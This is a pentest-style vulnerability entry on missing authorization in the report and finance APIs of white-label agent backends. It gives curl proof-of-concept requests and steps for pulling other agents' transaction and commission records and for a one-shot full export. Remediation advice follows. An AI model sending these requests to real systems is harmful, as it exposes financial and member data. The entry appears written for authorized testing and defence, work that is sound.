---
title: Report/Finance Endpoint Unauthorized Access (Site-wide Transaction Records and Agent Commissions)
cve: None (business logic)
severity: high
cvss: 8.6
product: White-label/agent backend report module
versions: Any
ports: 80, 443
keywords: report, finance, report, transaction records, commission, unauthorized access
entry: /api/report/* without authentication or with a regular token
verified: false
sources: Compiled from public sources (business logic category, no CVE)
---

## Fingerprint

```
/api/report/bet        /api/report/finance       /api/report/agent
/api/finance/order     /api/admin/report/export
Parameters: startDate, endDate, agentId, pageSize
```

## Prerequisites

- Regular account (or completely unauthenticated, depending on deployment).

## PoC

```bash
# 1) Try unauthenticated first
curl -s 'https://target/api/report/bet?startDate=2024-11-01&endDate=2024-11-05&pageSize=10'
# 200 + data ⇒ unauthorized access

# 2) Regular token + modified agentId
curl -s 'https://target/api/report/agent?agentId=1&startDate=2024-11-01' -H "Authorization: Bearer <regular token>"

# 3) Export endpoint (often missing auth checks, and can pull everything at once)
curl -s 'https://target/api/report/export?startDate=2024-01-01&endDate=2024-11-05' -o dump.xlsx
```

## Exploitation Steps

1. First try without a token; then try with a regular token; compare 200/403 responses.
2. Once hit, modify `agentId`/`uid` to obtain other agents' trees and transaction records (see `agent-hierarchy-privilege.md`).
3. Prioritize the export endpoint: retrieve all site-wide orders/withdrawals/commissions in one request, faster than paginating through lists.
4. Use the data to demonstrate impact scope (how many members, how much transaction volume); **do not export the full dataset**.
5. Evidence: one list request + total record count returned + field screenshots (redacted).

## Remediation and Mitigation

- Unified authentication for report endpoints + row-level filtering (only return the caller's own agent tree).
- Exports should use async jobs + permission checks + watermarking; rate-limit large reports.
- Auditing: who exported how many rows and when.

## References

- OWASP API Security Top 10: API1 BOLA / API5 BFLA.
